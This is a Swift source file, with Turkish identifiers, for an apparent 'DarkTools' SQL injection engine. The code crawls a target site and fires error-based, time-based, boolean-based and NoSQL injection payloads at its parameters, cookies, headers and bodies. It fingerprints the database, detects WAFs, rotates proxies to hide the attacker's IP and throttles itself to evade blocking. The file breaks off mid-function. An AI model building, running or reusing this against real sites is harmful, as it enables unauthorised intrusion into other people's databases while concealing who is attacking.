// Sources/DarkSQLiEngine.swift
import Foundation

// MARK: - Modeller

enum SQLiSiddet: String, CaseIterable, Identifiable {
    case hafif = "Hafif"
    case orta = "Orta"
    case agresif = "Agresif"
    var id: String { rawValue }
}

enum SQLiNoktaTuru: String, CaseIterable, Identifiable {
    case get = "GET Parametresi"
    case post = "POST Form"
    case json = "JSON Alanı"
    case xml = "XML Gövdesi"
    case cookie = "Cookie"
    case header = "HTTP Header"
    case path = "URL Path"
    case multipart = "Multipart Form"
    var id: String { rawValue }
}

enum SQLiProxyTuru: String, CaseIterable, Identifiable {
    case http = "HTTP"
    case https = "HTTPS"
    var id: String { rawValue }
}

struct SQLiProxyGirisi: Identifiable, Hashable {
    let id = UUID()
    var tur: SQLiProxyTuru
    var host: String
    var port: Int
    var kullaniciAdi: String
    var parola: String

    var anahtar: String { "\(tur.rawValue)|\(host)|\(port)|\(kullaniciAdi)" }
}

struct SQLiProxyYapilandirma {
    var etkin: Bool = false
    var girisler: [SQLiProxyGirisi] = []
    var rotasyonModu: Bool = true

    static let devreDisi = SQLiProxyYapilandirma()
}

/// Ham metin proxy listesini satır satır ayrıştırır. Geçersiz satırlar atlanır.
/// Desteklenen formatlar:
///   host:port
///   host:port:kullanici:parola
///   host(port)
///   host(port):kullanici:parola
///   http(s)://[kullanici:parola@]host:port
///   http(s)://[kullanici:parola@]host(port)
enum SQLiProxyAyristirici {
    static func listedenAyristir(_ metin: String) -> [SQLiProxyGirisi] {
        metin.split(separator: "\n")
            .map { $0.trimmingCharacters(in: .whitespaces) }
            .filter { !$0.isEmpty && !$0.hasPrefix("#") }
            .compactMap { satiriAyristir($0) }
    }

    static func satiriAyristir(_ satirHam: String) -> SQLiProxyGirisi? {
        var satir = satirHam
        var tur: SQLiProxyTuru = .http

        if satir.lowercased().hasPrefix("https://") {
            tur = .https
            satir = String(satir.dropFirst("https://".count))
        } else if satir.lowercased().hasPrefix("http://") {
            tur = .http
            satir = String(satir.dropFirst("http://".count))
        }

        var kullaniciAdi = ""
        var parola = ""
        if let atIndex = satir.lastIndex(of: "@") {
            let kimlikKismi = String(satir[satir.startIndex..<atIndex])
            satir = String(satir[satir.index(after: atIndex)...])
            let kimlikParcalari = kimlikKismi.split(separator: ":", maxSplits: 1).map(String.init)
            kullaniciAdi = kimlikParcalari.first ?? ""
            parola = kimlikParcalari.count > 1 ? kimlikParcalari[1] : ""
        }

        if let parantezAcIndex = satir.firstIndex(of: "("),
           let parantezKapaIndex = satir.firstIndex(of: ")"),
           parantezAcIndex < parantezKapaIndex {
            let host = String(satir[satir.startIndex..<parantezAcIndex]).trimmingCharacters(in: .whitespaces)
            let portMetni = String(satir[satir.index(after: parantezAcIndex)..<parantezKapaIndex])
            guard let port = Int(portMetni), !host.isEmpty else { return nil }

            if kullaniciAdi.isEmpty {
                let kalan = String(satir[satir.index(after: parantezKapaIndex)...])
                if kalan.hasPrefix(":") {
                    let kimlikParcalari = kalan.dropFirst().split(separator: ":").map(String.init)
                    if kimlikParcalari.count >= 2 {
                        kullaniciAdi = kimlikParcalari[0]
                        parola = kimlikParcalari[1]
                    }
                }
            }
            return SQLiProxyGirisi(tur: tur, host: host, port: port, kullaniciAdi: kullaniciAdi, parola: parola)
        }

        let parcalar = satir.split(separator: ":").map(String.init)
        guard parcalar.count >= 2, let port = Int(parcalar[1]) else { return nil }
        let host = parcalar[0]
        guard !host.isEmpty else { return nil }

        if kullaniciAdi.isEmpty, parcalar.count >= 4 {
            kullaniciAdi = parcalar[2]
            parola = parcalar[3]
        }

        return SQLiProxyGirisi(tur: tur, host: host, port: port, kullaniciAdi: kullaniciAdi, parola: parola)
    }
}

struct SQLiEnjeksiyonNoktasi {
    let ad: String
    let tur: SQLiNoktaTuru
    let orijinalDeger: String
    var kaynakSayfa: String = "" // crawl ile bulunan ek sayfalar için
}

struct SQLiHedefYapilandirma {
    var urlMetni: String
    var yontem: String = "GET"
    var postAlanlari: [String: String] = [:]
    var jsonGovdesi: String = ""
    var xmlGovdesi: String = ""
    var cookieler: [String: String] = [:]
    var ekBasliklar: [String: String] = [:]
    var multipartAlanlari: [String: String] = [:]
    var siddet: SQLiSiddet = .orta
    var istekArasiGecikmeMs: UInt64 = 250
    var proxy: SQLiProxyYapilandirma = .devreDisi
    var noktaEszamanlilik: Int = 3
    var otoCerezYakala: Bool = true
    // Yeni: site tarama (crawl)
    var crawlEtkin: Bool = false
    var azamiCrawlSayfa: Int = 15
    // Yeni: ikinci dereceden (second-order) izleme için takip URL'si (opsiyonel)
    var takipURL: String = ""
}

struct SQLiFinding: Identifiable {
    let id = UUID()
    let parametre: String
    let konum: String
    let tip: String
    let detay: String
    let risk: String
    let dbms: String?
    let payload: String
    var nokta: SQLiEnjeksiyonNoktasi? = nil
}

// MARK: - Proxy kimlik doğrulama

private final class DarkSQLiProxyYetkilendirici: NSObject, URLSessionTaskDelegate {
    let kullaniciAdi: String
    let parola: String

    init(kullaniciAdi: String, parola: String) {
        self.kullaniciAdi = kullaniciAdi
        self.parola = parola
    }

    func urlSession(_ session: URLSession, task: URLSessionTask,
                     didReceive challenge: URLAuthenticationChallenge,
                     completionHandler: @escaping (URLSession.AuthChallengeDisposition, URLCredential?) -> Void) {
        let yontem = challenge.protectionSpace.authenticationMethod
        guard challenge.previousFailureCount == 0, !kullaniciAdi.isEmpty,
              yontem == NSURLAuthenticationMethodHTTPBasic ||
              yontem == NSURLAuthenticationMethodNTLM ||
              yontem == NSURLAuthenticationMethodHTTPDigest else {
            completionHandler(.performDefaultHandling, nil)
            return
        }
        let kimlik = URLCredential(user: kullaniciAdi, password: parola, persistence: .forSession)
        completionHandler(.useCredential, kimlik)
    }
}

// MARK: - Motor

actor DarkSQLiEngine {

    private let azamiGovdeBayt = 3_000_000

    private let kullaniciAjanlari = [
        "DarkTools-SQLi/2.3",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko)",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko)"
    ]

    // Genişletilmiş DBMS hata imzaları (DB2, Firebird, Access, Informix, Sybase eklendi)
    private let hataImzalari: [(desen: String, dbms: String)] = [
        ("sql syntax", "MySQL/MariaDB"),
        ("mysql_fetch", "MySQL"),
        ("you have an error in your sql", "MySQL"),
        ("warning: mysql", "MySQL"),
        ("unclosed quotation mark", "SQL Server"),
        ("sqlite3::", "SQLite"),
        ("postgresql", "PostgreSQL"),
        ("ora-01756", "Oracle"),
        ("ora-00933", "Oracle"),
        ("odbc sql server driver", "SQL Server"),
        ("microsoft sql native client", "SQL Server"),
        ("sqlstate", "Genel SQL"),
        ("pg_query", "PostgreSQL"),
        ("mysqli_", "MySQL"),
        ("supplied argument is not a valid mysql", "MySQL"),
        ("syntax error at or near", "PostgreSQL"),
        ("unterminated quoted string", "SQLite/Genel"),
        ("quoted string not properly terminated", "Oracle"),
        ("sql command not properly ended", "Oracle"),
        ("npgsql.", "PostgreSQL"),
        ("sqlexception", "Genel SQL"),
        ("sqlcode", "DB2"),
        ("db2 sql error", "DB2"),
        ("com.ibm.db2", "DB2"),
        ("dynamic sql error", "Firebird"),
        ("firebird", "Firebird"),
        ("microsoft access driver", "MS Access"),
        ("odbc microsoft access", "MS Access"),
        ("syntax error in query expression", "MS Access"),
        ("informix odbc driver", "Informix"),
        ("com.informix.jdbc", "Informix"),
        ("sybase message", "Sybase"),
        ("sybase.*server message", "Sybase")
    ]

    private let hataPayloadlari = ["'", "\"", "' OR '1'='1", "\"--", "' OR 1=1--", "'))", "';", "`"]

    private let zamanPayloadlari: [(dbms: String, payload: String)] = [
        ("MySQL/MariaDB", "' OR SLEEP(6)-- -"),
        ("PostgreSQL", "'; SELECT pg_sleep(6)-- -"),
        ("SQL Server", "'; WAITFOR DELAY '0:0:6'-- -"),
        ("Oracle", "' OR 1=DBMS_LOCK.SLEEP(6)-- -")
    ]
    private let zamanEsigiSaniye: Double = 5.0
    private let zamanOlcumTekrari = 2

    private let dbmsFingerprintPayloadlari: [(dbms: String, payload: String)] = [
        ("MySQL/MariaDB", "' AND @@version IS NOT NULL-- -"),
        ("PostgreSQL", "' AND version() IS NOT NULL-- -"),
        ("SQL Server", "' AND @@version IS NOT NULL-- -"),
        ("Oracle", "' AND (SELECT banner FROM v$version WHERE rownum=1) IS NOT NULL-- -")
    ]

    private let noSqlPayloadlari: [(ad: String, deger: Any)] = [
        ("$ne bypass", ["$ne": NSNull()]),
        ("$gt bypass", ["$gt": ""]),
        ("$regex bypass", ["$regex": ".*"])
    ]

    private var dogrulanmisProxyler: [SQLiProxyGirisi] = []
    private var oturumOnbellek: [String: URLSession] = [:]
    private var yetkilendiriciOnbellek: [String: DarkSQLiProxyYetkilendirici] = [:]
    private var ardArdaEngellenmeSayisi: Int = 0

    private func oturumGetir(_ giris: SQLiProxyGirisi) -> URLSession {
        if let mevcut = oturumOnbellek[giris.anahtar] { return mevcut }

        let yapi = URLSessionConfiguration.ephemeral
        yapi.timeoutIntervalForRequest = 20

        var proxySozlugu: [AnyHashable: Any] = [:]
        switch giris.tur {
        case .http:
            proxySozlugu["HTTPEnable"] = true
            proxySozlugu["HTTPProxy"] = giris.host
            proxySozlugu["HTTPPort"] = giris.port
        case .https:
            proxySozlugu["HTTPSEnable"] = true
            proxySozlugu["HTTPSProxy"] = giris.host
            proxySozlugu["HTTPSPort"] = giris.port
        }
        yapi.connectionProxyDictionary = proxySozlugu

        let yeniOturum: URLSession
        if !giris.kullaniciAdi.isEmpty {
            let yeniYetkilendirici = DarkSQLiProxyYetkilendirici(kullaniciAdi: giris.kullaniciAdi, parola: giris.parola)
            yetkilendiriciOnbellek[giris.anahtar] = yeniYetkilendirici
            yeniOturum = URLSession(configuration: yapi, delegate: yeniYetkilendirici, delegateQueue: nil)
        } else {
            yeniOturum = URLSession(configuration: yapi, delegate: nil, delegateQueue: nil)
        }
        oturumOnbellek[giris.anahtar] = yeniOturum
        return yeniOturum
    }

    private func secilenOturum(_ proxy: SQLiProxyYapilandirma) -> URLSession? {
        guard proxy.etkin else { return .shared }
        guard !dogrulanmisProxyler.isEmpty else { return nil }
        let secilenGiris = proxy.rotasyonModu
            ? (dogrulanmisProxyler.randomElement() ?? dogrulanmisProxyler[0])
            : dogrulanmisProxyler[0]
        return oturumGetir(secilenGiris)
    }

    private func proxyListesiniDogrula(girisler: [SQLiProxyGirisi], hedefURL: String,
                                        ilerleme: @escaping (String) -> Void) async -> [SQLiProxyGirisi] {
        guard let url = URL(string: hedefURL) else { return [] }
        var calisanlar: [SQLiProxyGirisi] = []

        for (index, giris) in girisler.enumerated() {
            ilerleme("Proxy doğrulanıyor (\(index + 1)/\(girisler.count)): \(giris.host):\(giris.port)")
            let oturum = oturumGetir(giris)
            var istek = URLRequest(url: url)
            istek.httpMethod = "HEAD"
            istek.timeoutInterval = 8
            do {
                let (_, yanit) = try await oturum.data(for: istek)
                if (yanit as? HTTPURLResponse) != nil {
                    calisanlar.append(giris)
                }
            } catch {
                continue
            }
        }
        return calisanlar
    }

    private func oturumCerezleriniYakala(hedefURL: String, yapilandirma: SQLiHedefYapilandirma) async -> [String: String] {
        guard let url = URL(string: hedefURL) else { return [:] }
        guard let oturum = secilenOturum(yapilandirma.proxy) else { return [:] }
        var istek = URLRequest(url: url)
        istek.httpMethod = "GET"
        istek.timeoutInterval = 10
        istek.setValue(kullaniciAjanlari.randomElement() ?? "DarkTools-SQLi/2.3", forHTTPHeaderField: "User-Agent")
        for (ad, deger) in yapilandirma.ekBasliklar { istek.setValue(deger, forHTTPHeaderField: ad) }

        guard let (_, yanit) = try? await oturum.data(for: istek),
              let httpYanit = yanit as? HTTPURLResponse,
              let setCookie = httpYanit.allHeaderFields["Set-Cookie"] as? String else { return [:] }

        let cerezler = HTTPCookie.cookies(withResponseHeaderFields: ["Set-Cookie": setCookie], for: url)
        var sonuc: [String: String] = [:]
        for cerez in cerezler { sonuc[cerez.name] = cerez.value }
        return sonuc
    }

    private func adaptifGecikmeCarpani() -> UInt64 {
        switch ardArdaEngellenmeSayisi {
        case 0: return 1
        case 1...2: return 2
        case 3...5: return 4
        default: return 8
        }
    }

    private func durumKoduIzle(_ durumKodu: Int) {
        if durumKodu == 429 || durumKodu == 403 {
            ardArdaEngellenmeSayisi += 1
        } else {
            ardArdaEngellenmeSayisi = 0
        }
    }

    // MARK: - Site tarama (crawl) — sadece link/parametre keşfi, aynı domain

    private func sayfaHTMLGetir(_ url: URL, yapilandirma: SQLiHedefYapilandirma) async -> String? {
        guard let oturum = secilenOturum(yapilandirma.proxy) else { return nil }
        var istek = URLRequest(url: url)
        istek.httpMethod = "GET"
        istek.timeoutInterval = 10
        istek.setValue(kullaniciAjanlari.randomElement() ?? "DarkTools-SQLi/2.3", forHTTPHeaderField: "User-Agent")
        guard let (veri, _) = try? await oturum.data(for: istek) else { return nil }
        return String(data: veri, encoding: .utf8)
    }

    private func sayfadakiLinkleriCikar(_ html: String, taban: URL) -> [URL] {
        var sonuc: [URL] = []
        let desen = try? NSRegularExpression(pattern: "href\\s*=\\s*[\"']([^\"']+)[\"']", options: .caseInsensitive)
        let aralik = NSRange(html.startIndex..., in: html)
        desen?.enumerateMatches(in: html, range: aralik) { eslesme, _, _ in
            guard let eslesme, eslesme.numberOfRanges == 2,
                  let href = Range(eslesme.range(at: 1), in: html) else { return }
            let hamLink = String(html[href])
            if hamLink.hasPrefix("javascript:") || hamLink.hasPrefix("mailto:") || hamLink.hasPrefix("#") { return }
            if let cozulenURL = URL(string: hamLink, relativeTo: taban)?.absoluteURL {
                sonuc.append(cozulenURL)
            }
        }
        return sonuc
    }

    /// Hedefle aynı host üzerinde, sorgu parametresi içeren sayfaları keşfeder.
    /// Sadece tek seviye (derinlik 1) tarar; sayfa sayısı azamiSayfa ile sınırlıdır.
    func siteyiTara(baslangicURL: String, azamiSayfa: Int, yapilandirma: SQLiHedefYapilandirma,
                     ilerleme: @escaping (String) -> Void) async -> [String] {
        guard let baslangic = URL(string: baslangicURL), let baslangicHost = baslangic.host else { return [] }
        ilerleme("Site taranıyor (crawl)...")

        guard let anaHTML = await sayfaHTMLGetir(baslangic, yapilandirma: yapilandirma) else { return [] }
        let bulunanLinkler = sayfadakiLinkleriCikar(anaHTML, taban: baslangic)

        var gorulenler = Set<String>([baslangic.absoluteString])
        var sorguParametreliSayfalar: [String] = []

        for link in bulunanLinkler {
            if sorguParametreliSayfalar.count >= azamiSayfa { break }
            guard link.host == baslangicHost else { continue }
            guard !gorulenler.contains(link.absoluteString) else { continue }
            gorulenler.insert(link.absoluteString)
            if let bilesenler = URLComponents(url: link, resolvingAgainstBaseURL: false),
               let sorgular = bilesenler.queryItems, !sorgular.isEmpty {
                sorguParametreliSayfalar.append(link.absoluteString)
            }
        }

        ilerleme("Crawl tamamlandı: \(sorguParametreliSayfalar.count) parametreli sayfa bulundu.")
        return sorguParametreliSayfalar
    }

    // MARK: - Ana akış

    func taramayiBaslat(yapilandirma girisYapilandirma: SQLiHedefYapilandirma,
                         ilerleme: @escaping (String) -> Void) async -> [SQLiFinding] {
        var yapilandirma = girisYapilandirma
        var bulgular: [SQLiFinding] = []
        dogrulanmisProxyler = []
        oturumOnbellek = [:]
        yetkilendiriciOnbellek = [:]
        ardArdaEngellenmeSayisi = 0

        if yapilandirma.proxy.etkin {
            guard !yapilandirma.proxy.girisler.isEmpty else {
                ilerleme("veri yok (proxy etkin ama liste boş, gerçek IP'yi korumak için tarama başlatılmadı)")
                return bulgular
            }
            ilerleme("Proxy listesi doğrulanıyor (gerçek IP korunuyor)...")
            dogrulanmisProxyler = await proxyListesiniDogrula(
                girisler: yapilandirma.proxy.girisler,
                hedefURL: yapilandirma.urlMetni,
                ilerleme: ilerleme
            )
            guard !dogrulanmisProxyler.isEmpty else {
                ilerleme("veri yok (listedeki hiçbir proxy çalışmadı, gerçek IP'yi korumak için tarama başlatılmadı)")
                return bulgular
            }
            ilerleme("\(dogrulanmisProxyler.count)/\(yapilandirma.proxy.girisler.count) proxy çalışıyor, tarama başlıyor.")
        }

        if yapilandirma.otoCerezYakala {
            let yakalanan = await oturumCerezleriniYakala(hedefURL: yapilandirma.urlMetni, yapilandirma: yapilandirma)
            if !yakalanan.isEmpty {
                for (ad, deger) in yakalanan where yapilandirma.cookieler[ad] == nil {
                    yapilandirma.cookieler[ad] = deger
                }
                ilerleme("\(yakalanan.count) çerez oturumdan otomatik yakalandı.")
            }
        }

        guard let temelBilesenler = URLComponents(string: yapilandirma.urlMetni) else { return bulgular }

        var noktalar: [SQLiEnjeksiyonNoktasi] = []

        if let sorgular = temelBilesenler.queryItems {
            for s in sorgular {
                noktalar.append(SQLiEnjeksiyonNoktasi(ad: s.name, tur: .get, orijinalDeger: s.value ?? "1", kaynakSayfa: yapilandirma.urlMetni))
            }
        }

        let yolParcalari = temelBilesenler.path.split(separator: "/").map(String.init)
        for (i, parca) in yolParcalari.enumerated() {
            noktalar.append(SQLiEnjeksiyonNoktasi(ad: "yol[\(i)]", tur: .path, orijinalDeger: parca, kaynakSayfa: yapilandirma.urlMetni))
        }

        for (ad, deger) in yapilandirma.postAlanlari {
            noktalar.append(SQLiEnjeksiyonNoktasi(ad: ad, tur: .post, orijinalDeger: deger))
        }
        for (ad, deger) in yapilandirma.cookieler {
            noktalar.append(SQLiEnjeksiyonNoktasi(ad: ad, tur: .cookie, orijinalDeger: deger))
        }
        for (ad, deger) in yapilandirma.ekBasliklar {
            noktalar.append(SQLiEnjeksiyonNoktasi(ad: ad, tur: .header, orijinalDeger: deger))
        }
        for (ad, deger) in yapilandirma.multipartAlanlari {
            noktalar.append(SQLiEnjeksiyonNoktasi(ad: ad, tur: .multipart, orijinalDeger: deger))
        }
        if !yapilandirma.jsonGovdesi.isEmpty {
            noktalar.append(contentsOf: jsonAlanlariniCikar(yapilandirma.jsonGovdesi))
        }
        if !yapilandirma.xmlGovdesi.isEmpty {
            noktalar.append(contentsOf: xmlAlanlariniCikar(yapilandirma.xmlGovdesi))
        }

        // Crawl: ek sayfalardaki GET parametrelerini de nokta listesine ekle
        if yapilandirma.crawlEtkin {
            let bulunanSayfalar = await siteyiTara(baslangicURL: yapilandirma.urlMetni,
                                                    azamiSayfa: yapilandirma.azamiCrawlSayfa,
                                                    yapilandirma: yapilandirma, ilerleme: ilerleme)
            for sayfaURL in bulunanSayfalar {
                guard let bilesenler = URLComponents(string: sayfaURL), let sorgular = bilesenler.queryItems else { continue }
                for s in sorgular {
                    noktalar.append(SQLiEnjeksiyonNoktasi(ad: s.name, tur: .get, orijinalDeger: s.value ?? "1", kaynakSayfa: sayfaURL))
                }
            }
        }

        guard !noktalar.isEmpty else { return bulgular }

        if let ilkNokta = noktalar.first,
           let ilkIstek = istekUretVeDoldur(nokta: ilkNokta, yeniDeger: ilkNokta.orijinalDeger,
                                             temelBilesenler: URLComponents(string: ilkNokta.kaynakSayfa.isEmpty ? yapilandirma.urlMetni : ilkNokta.kaynakSayfa) ?? temelBilesenler,
                                             yapilandirma: yapilandirma),
           let sonuc = await istekGonderDetayli(ilkIstek, yapilandirma: yapilandirma) {
            if let waf = wafImzasiVarMi(basliklar: sonuc.basliklar, govde: sonuc.govde) {
                bulgular.append(SQLiFinding(parametre: "-", konum: "Genel", tip: "WAF Tespiti",
                                             detay: "\(waf) algılandı, sonuçlar filtrelenmiş/engellenmiş olabilir",
                                             risk: "Bilgi", dbms: nil, payload: "-"))
            }
        }

        let eszamanlilik = max(1, min(yapilandirma.noktaEszamanlilik, 6))
        var sira = 0
        ilerleme("Tarama başlıyor: \(noktalar.count) nokta, \(eszamanlilik) eşzamanlı.")

        await withTaskGroup(of: SQLiFinding?.self) { grup in
            func sonrakiGorevEkle() {
                guard sira < noktalar.count else { return }
                let nokta = noktalar[sira]
                sira += 1
                grup.addTask {
                    if Task.isCancelled { return nil }
                    let noktaBilesenler = URLComponents(string: nokta.kaynakSayfa.isEmpty ? yapilandirma.urlMetni : nokta.kaynakSayfa) ?? temelBilesenler
                    ilerleme("Test ediliyor (\(nokta.tur.rawValue)): \(nokta.ad)")
                    var bulgu = await self.noktayiTestEt(nokta: nokta, temelBilesenler: noktaBilesenler, yapilandirma: yapilandirma)

                    // İkinci dereceden (second-order) izleme: takipURL verilmişse, bulgu bulunmasa bile
                    // bir izleme denemesi yap (sadece yansıma kontrolü, veri çekilmez).
                    if bulgu == nil, !yapilandirma.takipURL.isEmpty {
                        bulgu = await self.ikinciDereceTestEt(nokta: nokta, temelBilesenler: noktaBilesenler, yapilandirma: yapilandirma)
                    }

                    let gecikme = await self.gecikmeHesapla(yapilandirma.istekArasiGecikmeMs)
                    try? await Task.sleep(nanoseconds: gecikme)
                    return bulgu
                }
            }

            for _ in 0..<eszamanlilik { sonrakiGorevEkle() }

            while let sonuc = await grup.next() {
                if let sonuc { bulgular.append(sonuc) }
                if Task.isCancelled {
                    ilerleme("Tarama iptal edildi.")
                    break
                }
                sonrakiGorevEkle()
            }
        }

        return bulgular
    }

    func tekNoktayiTestEt(nokta: SQLiEnjeksiyonNoktasi, urlMetni: String, yapilandirma: SQLiHedefYapilandirma) async -> SQLiFinding? {
        let kaynak = nokta.kaynakSayfa.isEmpty ? urlMetni : nokta.kaynakSayfa
        guard let temelBilesenler = URLComponents(string: kaynak) else { return nil }
        return await noktayiTestEt(nokta: nokta, temelBilesenler: temelBilesenler, yapilandirma: yapilandirma)
    }

    private func gecikmeHesapla(_ temelMs: UInt64) -> UInt64 {
        let carpan = adaptifGecikmeCarpani()
        guard temelMs > 0 || carpan > 1 else { return 0 }
        let taban = max(temelMs, 100)
        let jitter = UInt64.random(in: 0...(taban / 2 + 1))
        return (taban * carpan + jitter) * 1_000_000
    }

    // MARK: - JSON / XML alan çıkarımı

    private func jsonAlanlariniCikar(_ govde: String) -> [SQLiEnjeksiyonNoktasi] {
        guard let veri = govde.data(using: .utf8),
              let nesne = try? JSONSerialization.jsonObject(with: veri) as? [String: Any] else { return [] }
        return nesne.compactMap { anahtar, deger in
            guard let metinDeger = deger as? String ?? (deger as? NSNumber)?.stringValue else { return nil }
            return SQLiEnjeksiyonNoktasi(ad: anahtar, tur: .json, orijinalDeger: metinDeger)
        }
    }

    private func xmlAlanlariniCikar(_ govde: String) -> [SQLiEnjeksiyonNoktasi] {
        var sonuc: [SQLiEnjeksiyonNoktasi] = []
        let desen = try? NSRegularExpression(pattern: "<([a-zA-Z0-9_]+)>([^<]*)</\\1>")
        let aralik = NSRange(govde.startIndex..., in: govde)
        desen?.enumerateMatches(in: govde, range: aralik) { eslesme, _, _ in
            guard let eslesme, eslesme.numberOfRanges == 3,
                  let adAraligi = Range(eslesme.range(at: 1), in: govde),
                  let degerAraligi = Range(eslesme.range(at: 2), in: govde) else { return }
            sonuc.append(SQLiEnjeksiyonNoktasi(ad: String(govde[adAraligi]), tur: .xml, orijinalDeger: String(govde[degerAraligi])))
        }
        return sonuc
    }

    // MARK: - İkinci dereceden (second-order) izleme — sadece yansıma kontrolü

    private func ikinciDereceTestEt(nokta: SQLiEnjeksiyonNoktasi, temelBilesenler: URLComponents,
                                     yapilandirma: SQLiHedefYapilandirma) async -> SQLiFinding? {
        guard let takipURL = URL(string: yapilandirma.takipURL) else { return nil }
        let marker = "dtm\(Int.random(in: 100000...999999))"

        guard let istek = istekUretVeDoldur(nokta: nokta, yeniDeger: nokta.orijinalDeger + marker,
                                             temelBilesenler: temelBilesenler, yapilandirma: yapilandirma) else { return nil }
        _ = await istekGonderDetayli(istek, yapilandirma: yapilandirma)

        guard let oturum = secilenOturum(yapilandirma.proxy) else { return nil }
        var takipIstegi = URLRequest(url: takipURL)
        takipIstegi.timeoutInterval = 10
        guard let (veri, _) = try? await oturum.data(for: takipIstegi),
              let govde = String(data: veri, encoding: .utf8) else { return nil }

        if govde.contains(marker) {
            return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                tip: "Olası İkinci Dereceden (Second-Order) Enjeksiyon İzi",
                                detay: "\(nokta.ad) alanına yazılan değer takip URL'sinde değiştirilmeden görüldü; enjeksiyon başka bir sayfada tetiklenebilir",
                                risk: "Orta", dbms: nil, payload: marker)
        }
        return nil
    }

    // MARK: - Hata tabanlı testler (paralel)

    private func hataTabanliTestEt(nokta: SQLiEnjeksiyonNoktasi, temelBilesenler: URLComponents,
                                    yapilandirma: SQLiHedefYapilandirma) async -> SQLiFinding? {
        await withTaskGroup(of: SQLiFinding?.self) { grup -> SQLiFinding? in
            for payload in hataPayloadlari {
                grup.addTask {
                    guard let istek = await self.istekUretVeDoldur(nokta: nokta, yeniDeger: nokta.orijinalDeger + payload,
                                                                    temelBilesenler: temelBilesenler, yapilandirma: yapilandirma) else { return nil }
                    guard let sonuc = await self.istekGonderDetayli(istek, yapilandirma: yapilandirma) else { return nil }
                    await self.durumKoduIzle(sonuc.durumKodu)
                    if let eslesme = await self.hataImzasiVarMi(sonuc.govde) {
                        let surum = await self.surumBilgisiCikar(govde: sonuc.govde, dbmsAnahtarKelime: eslesme.imza)
                        let surumEki = surum.map { ", olası sürüm: \($0)" } ?? ""
                        return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                            tip: "Error-based SQL Injection",
                                            detay: "İmza: \(eslesme.imza), HTTP: \(sonuc.durumKodu)\(surumEki)",
                                            risk: "Yüksek", dbms: eslesme.dbms, payload: payload)
                    }
                    if sonuc.durumKodu == 500 {
                        return SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                            tip: "Olası Error-based SQL Injection",
                                            detay: "Payload sunucu hatasına (HTTP 500) yol açtı, imza net değil",
                                            risk: "Orta", dbms: nil, payload: payload)
                    }
                    return nil
                }
            }
            for await sonuc in grup {
                if let sonuc {
                    grup.cancelAll()
                    return sonuc
                }
            }
            return nil
        }
    }

    /// Hata gövdesinden kaba bir sürüm bilgisi çıkarmaya çalışır (yalnızca bilgi amaçlı,
    /// komut çalıştırma veya veri çekme içermez).
    private func surumBilgisiCikar(govde: String, dbmsAnahtarKelime: String) -> String? {
        let kucuk = govde.lowercased()
        guard let anahtarAraligi = kucuk.range(of: dbmsAnahtarKelime) else { return nil }
        let baslangic = kucuk.index(anahtarAraligi.lowerBound, offsetBy: -40, limitedBy: kucuk.startIndex) ?? kucuk.startIndex
        let bitis = kucuk.index(anahtarAraligi.upperBound, offsetBy: 60, limitedBy: kucuk.endIndex) ?? kucuk.endIndex
        let cevre = String(kucuk[baslangic..<bitis])
        guard let desen = try? NSRegularExpression(pattern: "\\b\\d+\\.\\d+(\\.\\d+)?\\b") else { return nil }
        let aralik = NSRange(cevre.startIndex..., in: cevre)
        guard let eslesme = desen.firstMatch(in: cevre, range: aralik),
              let r = Range(eslesme.range, in: cevre) else { return nil }
        return String(cevre[r])
    }

    // MARK: - Nokta test algoritması

    private func noktayiTestEt(nokta: SQLiEnjeksiyonNoktasi, temelBilesenler: URLComponents,
                                yapilandirma: SQLiHedefYapilandirma) async -> SQLiFinding? {

        func istekUret(_ deger: String) -> URLRequest? {
            istekUretVeDoldur(nokta: nokta, yeniDeger: deger, temelBilesenler: temelBilesenler, yapilandirma: yapilandirma)
        }
        func gonder(_ istek: URLRequest?) async -> (govde: String, durumKodu: Int)? {
            guard let sonuc = await istekGonderDetayli(istek, yapilandirma: yapilandirma) else { return nil }
            durumKoduIzle(sonuc.durumKodu)
            return (sonuc.govde, sonuc.durumKodu)
        }
        func sureOlc(_ istek: URLRequest?) async -> TimeInterval? {
            await yanitSuresi(istek, yapilandirma: yapilandirma)
        }

        if let bulgu = await hataTabanliTestEt(nokta: nokta, temelBilesenler: temelBilesenler, yapilandirma: yapilandirma) {
            var b = bulgu; b.nokta = nokta; return b
        }
        if Task.isCancelled { return nil }

        var toplamSure: TimeInterval = 0
        var basariliOlcum = 0
        for _ in 0..<zamanOlcumTekrari {
            if Task.isCancelled { return nil }
            if let s = await sureOlc(istekUret(nokta.orijinalDeger)) { toplamSure += s; basariliOlcum += 1 }
        }
        if basariliOlcum > 0 {
            let temelSure = toplamSure / Double(basariliOlcum)
            for zp in zamanPayloadlari {
                if Task.isCancelled { return nil }
                guard let istek = istekUret(nokta.orijinalDeger + zp.payload) else { continue }
                let sure = await sureOlc(istek) ?? 0
                if sure - temelSure >= zamanEsigiSaniye {
                    var b = SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                         tip: "Time-based kör SQL Injection",
                                         detay: "Gecikme: \(String(format: "%.1f", sure))sn (temel: \(String(format: "%.1f", temelSure))sn)",
                                         risk: "Yüksek", dbms: zp.dbms, payload: zp.payload)
                    b.nokta = nokta
                    return b
                }
            }
        }
        if Task.isCancelled { return nil }

        let taban = await gonder(istekUret(nokta.orijinalDeger))

        if let taban,
           let normal2 = await gonder(istekUret(nokta.orijinalDeger)),
           taban.govde.count == normal2.govde.count,
           let dogru = await gonder(istekUret(nokta.orijinalDeger + "' AND '1'='1")),
           let yanlis = await gonder(istekUret(nokta.orijinalDeger + "' AND '1'='2")) {
            if dogru.govde.count == taban.govde.count && yanlis.govde.count != taban.govde.count {
                var b = SQLiFinding(parametre: nokta.ad, konum: nokta.tur.rawValue,
                                     tip: "Boolean-based kör SQL Injection",
                                     detay: "Doğru koşul normalle aynı (\(dogru.govde.count) bayt), yanlış koşul farklı (\(yanlis.govde.count) bayt)",
                                     risk: "Orta", dbms: nil, payload: "' AND '1'='1' / '1'='2'")
                b.nokta = nokta
                return b
            }
        }
        if Task.isCancelled { return nil }

        guard yapilandirma.siddet != .hafif else { return nil }

        if let taban {
            // ORDER BY ile daha isabetli sütun sayısı tespiti (kör UNION denemesinden önce)
